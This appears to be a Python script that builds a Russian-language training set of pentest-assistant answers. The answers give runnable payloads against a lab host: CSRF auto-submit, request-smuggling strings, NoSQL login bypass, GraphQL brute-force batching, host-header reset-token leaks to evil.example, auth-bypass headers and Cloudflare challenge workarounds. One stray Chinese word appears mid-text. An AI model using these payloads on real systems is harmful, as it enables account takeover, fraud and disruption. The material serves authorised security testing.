PoC собираю как HTML-страницу, которая автоматически отправляет форму:

```html
<form action="https://lab.example/settings/email" method="POST" id="f">
  <input name="email" value="attacker@example.net">
</form>
<script>document.forms.f.submit()</script>
```

CSRF без влияния — это не находка. Влияние: смена email ведёт к сбросу пароля и захвату аккаунта. Тогда это цепочка и 8+. Смена никнейма — 4–5.

CORS проверяю отдельно и не смешиваю с CSRF:

```bash
curl -s -H 'Origin: https://evil.example' -D - -o /dev/null https://lab.example/api/me | grep -i 'access-control-'
```

`Access-Control-Allow-Origin: https://evil.example` + `Allow-Credentials: true` — чтение данных с чужого origin, это `C:H`. `Access-Control-Allow-Origin: *` без credentials — данные и так публичные, влияния нет.""",
)

# ---------------------------------------------------------------- race condition
add(
    "Проверь race condition на списание баланса: POST /api/redeem",
    """Гонка доказывается только одновременными запросами и наблюдаемым превышением лимита.

Подготовка: один код/купон, несколько параллельных запросов с одинаковым телом.

```bash
# последовательно — базовый контроль
for i in 1 2 3; do
  curl -s -X POST -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \\
    -d '{"code":"SAVE100"}' https://lab.example/api/redeem -w ' %{http_code}\\n'
done
```

Последовательно второй запрос должен вернуть «уже использован». Теперь одновременно, с барьером:

```bash
seq 1 20 | xargs -P 20 -I{} curl -s -X POST -H "Authorization: Bearer $T" \\
  -H 'Content-Type: application/json' -d '{"code":"SAVE100"}' \\
  https://lab.example/api/redeem -o /tmp/r{}.json -w '{} %{http_code}\\n'
grep -l '"ok":true' /tmp/r*.json | wc -l
```

Два и более успешных ответа на одноразовый код — гонка подтверждена. Проверяю баланс до и после:

```bash
curl -s -H "Authorization: Bearer $T" https://lab.example/api/balance
```

Если баланс вырос на 200 вместо 100 — влияние на деньги, `I:H`.

Технические детали, без которых тест врёт:

- HTTP/1.1 keep-alive на одном соединении сериализует запросы. Нужны отдельные соединения или HTTP/2 multiplexing.
- Прокси и балансировщик могут разносить запросы по разным бэкендам, и тогда гонки нет вовсе. Проверяю заголовки (`X-Backend`, разные IP в ответе).
- Один успешный ответ при 20 запросах — это норма, не гонка.

Классические цели: купоны, переводы, лайки, голосование, регистрация с уникальным email, лимит попыток входа. В каждом случае доказательство — счётчик, который превысил лимит.""",
)

# ---------------------------------------------------------------- smuggling
add(
    "Проверь HTTP request smuggling: фронт nginx, бэкенд за ним",
    """Smuggling — самый опасный для инфраструктуры тест, потому что он ломает очередь запросов для других клиентов. Делаю только на согласованном стенде.

Сначала определяю, есть ли вообще расхождение в разборе границ. Безопасный детектор — задержка, не отравление очереди:

```bash
# CL.TE: фронт верит Content-Length, бэкенд — Transfer-Encoding
printf 'POST / HTTP/1.1\\r\\nHost: lab.example\\r\\nContent-Length: 6\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n0\\r\\n\\r\\nX' | \\
  timeout 10 openssl s_client -quiet -connect lab.example:443 -servername lab.example 2>/dev/null | head -5
```

Если ответ приходит мгновенно — расхождения нет или оно не эксплуатируется. Если запрос висит до таймаута — бэкенд ждёт продолжения тела, это признак CL.TE.

Обратный вариант TE.CL:

```bash
printf 'POST / HTTP/1.1\\r\\nHost: lab.example\\r\\nContent-Length: 4\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n5c\\r\\nGPOST / HTTP/1.1\\r\\n\\r\\n0\\r\\n\\r\\n' | \\
  timeout 10 openssl s_client -quiet -connect lab.example:443 -servername lab.example 2>/dev/null | head -5
```

Признак эксплуатации — второй ответ на «закопанный» запрос приходит в чужое соединение. Проверять это на живом трафике нельзя: можно отравить ответ другому пользователю.

Безопасная альтернатива для доказательства — smuggling в собственный бэкенд-порт, если он доступен напрямую, или на изолированном стенде с тем же стеком.

Что чаще находят на практике: обход ACL через `Transfer-Encoding: chunked` + `Content-Length` и рассинхрон при `TE: xchunked`. Проверяю, что фронт отвергает двусмысленные запросы:

```bash
curl -s -o /dev/null -w '%{http_code}\\n' -H 'Transfer-Encoding: chunked' -H 'Content-Length: 5' \\
  --data-binary 'hello' https://lab.example/
# 400 — хорошо, 200 — потенциально уязвимо
```

Если не удаётся доказать без риска для продакшена — фиксирую как «требует проверки на изолированном стенде», с описанием гипотезы и конфигурации. Это честнее, чем выдуманный результат.""",
)

# ---------------------------------------------------------------- prototype pollution / NoSQL
add(
    "Проверь prototype pollution в JSON-эндпоинте и NoSQL-инъекцию в логине",
    """Два разных класса, но оба про то, что ввод становится структурой, а не значением.

Prototype pollution (Node.js):

```bash
curl -s -X POST https://lab.example/api/merge -H 'Content-Type: application/json' \\
  -d '{"__proto__":{"polluted":"yes"}}' -w '\\n%{http_code}\\n'
curl -s https://lab.example/api/status | grep -o '"polluted":"yes"'
```

Маркер появился в ответе другого эндпоинта — загрязнение подтверждено и оно глобальное для процесса. Проверяю также `constructor.prototype` — часто `__proto__` фильтруют, а это нет.

Эскалация: pollution → подмена `isAdmin` в проверке прав, или RCE через `child_process` в уязвимой библиотеке. Без подтверждённой эскалации это `I:L`.

NoSQL-инъекция в логине (MongoDB):

```bash
# обычный вход
curl -s -X POST https://lab.example/api/login -H 'Content-Type: application/json' \\
  -d '{"user":"alice","pass":"wrong"}' -w '\\n%{http_code}\\n'
# оператор вместо строки
curl -s -X POST https://lab.example/api/login -H 'Content-Type: application/json' \\
  -d '{"user":"admin","pass":{"$ne":"x"}}' -w '\\n%{http_code}\\n'
# обход через $gt / $regex
curl -s -X POST https://lab.example/api/login -H 'Content-Type: application/json' \\
  -d '{"user":{"$regex":"^adm"},"pass":{"$gt":""}}' -w '\\n%{http_code}\\n'
```

Разница: 401 при正常 и 200 с токеном при операторе — инъекция подтверждена. Проверяю, что токен реально рабочий:

```bash
curl -s -H "Authorization: Bearer <полученный>" https://lab.example/api/me
```

`{"user":"admin"}` — вход выполнен. Это уже auth bypass, 9+.

Та же логика для LDAP (`*)(uid=*`), XPath (`' or '1'='1`), GraphQL (introspection + поле, доступное только админу). Принцип один: подставляю структуру вместо скаляра и смотрю, изменилось ли поведение авторизации.""",
)

# ---------------------------------------------------------------- GraphQL
add(
    "Проверь GraphQL: /graphql отвечает, introspection не закрыт",
    """Порядок: introspection → схема → поля с правами → batch-атаки.

```bash
curl -s -X POST https://lab.example/graphql -H 'Content-Type: application/json' \\
  -d '{"query":"{__schema{types{name kind fields{name}}}}"}' -o schema.json
python3 -c "
import json;d=json.load(open('schema.json'))
t=d.get('data',{}).get('__schema',{}).get('types',[])
print('types',len(t))
for x in t:
    if x['name'].startswith('__'): continue
    print(x['name'], [f['name'] for f in (x.get('fields') or [])][:8])
" 2>&1 | head -20
```

Introspection открыт — это информация, не уязвимость. Уязвимость начинается там, где поле отдаёт чужие данные или мутация меняет чужие объекты.

Проверяю авторизацию на уровне полей: часто `user(id:)` защищён, а `node(id:)` или `users(filter:)` — нет.

```bash
curl -s -X POST https://lab.example/graphql -H 'Content-Type: application/json' \\
  -H "Authorization: Bearer $B" \\
  -d '{"query":"{user(id:\"1001\"){email role}}"}' -w '\\n%{http_code}\\n'
```

Batch-атаки: массив запросов обходит rate limit, а алиасы обходят лимит попыток.

```bash
curl -s -X POST https://lab.example/graphql -H 'Content-Type: application/json' \\
  -d '{"query":"mutation{a:login(user:\"admin\",pass:\"1\"){ok} b:login(user:\"admin\",pass:\"2\"){ok} c:login(user:\"admin\",pass:\"3\"){ok}}"}'
```

Три попытки в одном запросе — если счётчик инкрементируется на запрос, а не на попытку, это обход защиты от перебора.

Глубокие и циклические запросы — DoS-вектор; не запускаю на проде без разрешения. Проверяю только наличие лимита глубины:

```bash
-d '{"query":"{user(id:\"1\"){posts{author{posts{author{posts{id}}}}}}}"}'
```

Отчёт: introspection открыт — info. Поле без авторизации, отдающее чужие данные — IDOR с `C:H`. Batch-обход лимита — medium. Не смешиваю.""",
)

# ---------------------------------------------------------------- open redirect / host header
add(
    "Проверь open redirect и host header injection в сбросе пароля",
    """Open redirect опасен не сам по себе, а как часть цепочки с OAuth/SSO и фишингом.

```bash
for p in '//evil.example' 'https://evil.example' '/\\\\evil.example' '%2f%2fevil.example' 'https:evil.example'; do
  printf '%-24s ' "$p"
  curl -s -o /dev/null -D - -G https://lab.example/redirect --data-urlencode "next=$p" \\
    | grep -iE '^(location|http/)' | tr -d '\\r' | paste -sd' '
done
```

`Location: https://evil.example` — редирект на чужой домен. Проверяю вариант с `@`: `https://lab.example@evil.example` — парсеры читают по-разному, и это частая дыра.

Host header injection в сбросе пароля:

```bash
curl -s -X POST https://lab.example/forgot -H 'Host: evil.example' -d 'email=victim@example.com' -w '\\n%{http_code}\\n'
curl -s -X POST https://lab.example/forgot -H 'X-Forwarded-Host: evil.example' -d 'email=victim@example.com'
```

Если письмо уходит со ссылкой на `evil.example`, токен сброса утекает атакующему. Проверяю, есть ли письмо в тестовом ящике — без этого «возможно, утекает» остаётся гипотезой.

Цепочка, которую оформляю как одну находку: open redirect + OAuth `redirect_uri` без строгой проверки = кража кода авторизации. Отдельно: `redirect_uri` с подменённым хостом проверяю всегда, это самый частый путь к захвату аккаунта.

Калибровка: редирект без цепочки — 4–5. С OAuth-кодом и подтверждённым входом в чужой аккаунт — 9+.""",
)

# ---------------------------------------------------------------- auth bypass
add(
    "Проверь обход аутентификации через заголовки и пути",
    """Набор дешёвых проверок, которые часто дают результат именно на внутренних панелях.

Заголовки, которым верят прокси и приложения:

```bash
for h in 'X-Forwarded-For: 127.0.0.1' 'X-Real-IP: 127.0.0.1' 'X-Originating-IP: 127.0.0.1' \\
         'X-Remote-IP: 127.0.0.1' 'X-Client-IP: 127.0.0.1' 'X-Forwarded-Host: localhost' \\
         'X-Original-URL: /admin' 'X-Rewrite-URL: /admin'; do
  printf '%-36s ' "$h"
  curl -s -o /dev/null -H "$h" -w '%{http_code}\\n' https://lab.example/admin
done
```

`200` там, где без заголовка `302`/`403` — обход подтверждён. Повторяю с `X-Forwarded-For` цепочкой (`127.0.0.1, 10.0.0.1`), потому что некоторые приложения берут последний элемент.

Обход через путь:

```
/admin        -> 403
/Admin        -> 200  (регистр)
/admin/       -> 200  (слэш)
/admin/..;/   -> 200  (Tomcat)
//admin       -> 200
/admin%2f     -> 200
/./admin      -> 200
```

Проверяю пачкой и сравниваю с baseline, а не по одному:

```bash
for p in /admin /Admin /admin/ /admin/. /admin%2f /%2fadmin '/admin/..;/' '//admin'; do
  printf '%-14s ' "$p"; curl -s -o /dev/null -w '%{http_code} %{size_download}\\n' "https://lab.example$p"
done
```

Обход через параметр: `?debug=1`, `?admin=true`, `?role=admin`, `.json`-суффикс (`/admin.json`), `Accept: application/json`.

Доказательство обхода: доступ к данным или функции, которые до этого были закрыты. `200` на странице логина — не обход. Поэтому всегда сравниваю содержимое: есть ли список пользователей, кнопка удаления, чужой email.

Если ничего не сработало — фиксирую как «проверено N векторов, обход не найден». Это тоже результат, и он полезен заказчику.""",
)

# ---------------------------------------------------------------- misc
add(
    "Как ты выбираешь, что проверять первым, когда времени мало?",
    """Приоритет строю по вероятности × влиянию × стоимости проверки, а не по списку OWASP сверху вниз.

Порядок, который работает на реальных веб-приложениях:

1. **Аутентификация и сессии.** Если сломан вход, остальное неважно. Проверяю: перечисление пользователей (разные ответы на существующий/несуществующий логин), отсутствие лимита попыток, сброс пароля (host header, предсказуемый токен), JWT (alg, секрет).
2. **Авторизация на объектах.** IDOR — самый частый источник критичных находок. Беру два аккаунта и прохожу все эндпоинты с числовыми/UUID идентификаторами.
3. **Инъекции там, где есть БД.** Параметры, которые явно идут в запрос: фильтры, сортировки, поиск, `id`.
4. **Загрузка файлов и шаблоны.** Прямой путь к RCE.
5. **SSRF и исходящие запросы.** Особенно если есть интеграции, вебхуки, импорт по URL.
6. **Клиентские уязвимости.** XSS, CSRF, CORS — после серверных, потому что влияние обычно ниже.

Что делаю в первую очередь при жёстком лимите времени (30–60 минут):

```bash
# 1. технология и версии
whatweb -a 3 https://lab.example | head -20
# 2. заголовки безопасности и cookie
curl -sI https://lab.example | grep -iE 'server|x-powered-by|set-cookie|content-security-policy|strict-transport'
# 3. открытые пути
ffuf -u https://lab.example/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \\
  -mc 200,204,301,302,401,403 -rate 40 -t 20 -o /tmp/dirs.json -of json
# 4. быстрые шаблоны
nuclei -u https://lab.example -severity critical,high -rl 30 -silent
```

Дальше — ручная работа по тому, что нашлось. Автоматика даёт лиды, не находки.

Чего не делаю в спешке: не запускаю `--risk=3` в sqlmap, не брутфорсю пароли без согласования, не запускаю smuggling на живом трафике. Ошибка в спешке стоит дороже, чем найденная уязвимость.

Если время кончилось, а находок нет — отдаю отчёт с картой поверхности, списком проверенного и списком непроверенного. Это честный результат и он позволяет продолжить работу, а не начинать заново.""",
)

add(
    "Сайт за Cloudflare, обычные инструменты получают 403. Что делаешь?",
    """Сначала отличаю блокировку от нормального ответа: 403 от Cloudflare и 403 от приложения — разные вещи.

```bash
curl -s -D /tmp/h.txt -o /tmp/b.html https://lab.example/
grep -iE '^(http/|server|cf-ray|cf-mitigated|cf-cache-status)' /tmp/h.txt
grep -ciE 'challenge-platform|cf_chl_|just a moment|attention required' /tmp/b.html
```

Три исхода:

1. `server: cloudflare` + в теле `challenge-platform` — JS-challenge. Нужен браузерный клиент с исполнением JS, а не смена User-Agent.
2. `403` + `cf-mitigated: challenge` — managed challenge, часто решается браузером с живым TLS-отпечатком.
3. `403` без маркеров Cloudflare — это WAF приложения или запрет по IP/гео. Cloudflare тут ни при чём, и обходить нечего.

Мой порядок действий:

```bash
# 1. TLS-отпечаток браузера, без JS
cf-fetch -i https://lab.example/ -o /tmp/cf.html
# 2. если JS-challenge — headless-браузер
agent-browser open https://lab.example/
agent-browser wait --text "Каталог"
agent-browser get text body | head -30
# 3. проверяю, что получил реальную страницу, а не заглушку
grep -c 'challenge-platform' /tmp/cf.html
```

Ключевое: `cf-fetch` помогает против TLS/JA3-фингерпринтинга и простых правил, но не против Turnstile. Если в браузере висит интерактивная капча — это ограничение теста, а не повод искать обход. Обход капчи я не делаю: это уже не пентест.

Для сканеров: если базовый GET проходит через `cf-fetch`, но `nuclei` получает 403, снижаю темп и передаю cookies из браузерной сессии:

```bash
nuclei -u https://lab.example -rl 10 -c 2 -H "Cookie: cf_clearance=..." -severity high,critical
```

`cf_clearance` привязан к IP и User-Agent. Если IP меняется (прокси, ротация), cookie перестаёт работать — это частая причина «сканер сломался».

Что фиксирую в отчёте: обычный статус, статус через cf-fetch, статус в браузере, и вердикт — «доступно», «доступно с браузерным клиентом», «недоступно, требуется интерактивный обход». Третий вариант — законный результат теста.""",
)
